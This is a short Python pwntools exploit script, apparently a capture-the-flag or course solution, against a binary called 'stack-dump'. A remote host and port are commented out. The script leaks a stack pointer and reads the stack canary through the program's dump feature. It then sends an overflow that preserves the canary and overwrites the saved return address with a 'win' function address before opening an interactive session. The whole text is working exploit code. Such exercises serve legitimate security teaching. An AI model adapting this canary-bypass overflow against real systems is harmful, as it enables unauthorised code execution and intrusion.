from pwn import *

# p = remote('6447.lol', 2004)
p = process("./stack-dump")

p.recvuntil(b"pointer ")
ext = p.recvline().strip()
log.info(f"{ext}")
canary_addr = p64(int(ext, 16) + 65)
print(canary_addr)

p.sendline(b'i')
p.sendline(canary_addr + b'\n')

p.sendline(b'd')

p.recvuntil(b'at ')

ext2 = p.recvline().strip()
log.info(f"{ext2}")
canary = ext2.split(b": ")[1]
canary2 = ext2.split(b": ")[1][0:8]

log.info(f"{canary}")
log.info(f"{u64(canary2)}")

p.sendline(b'i')
win = 0x4012f6
overflow_till_canary = b'A' * 56
overflow_after_canary = b'a' * 16
rbp = b'A' * 8
rip = p64(win)
p.sendline(overflow_till_canary + canary2 + overflow_after_canary + rbp + rip + b'\n')

p.sendline(b'q')

p.interactive()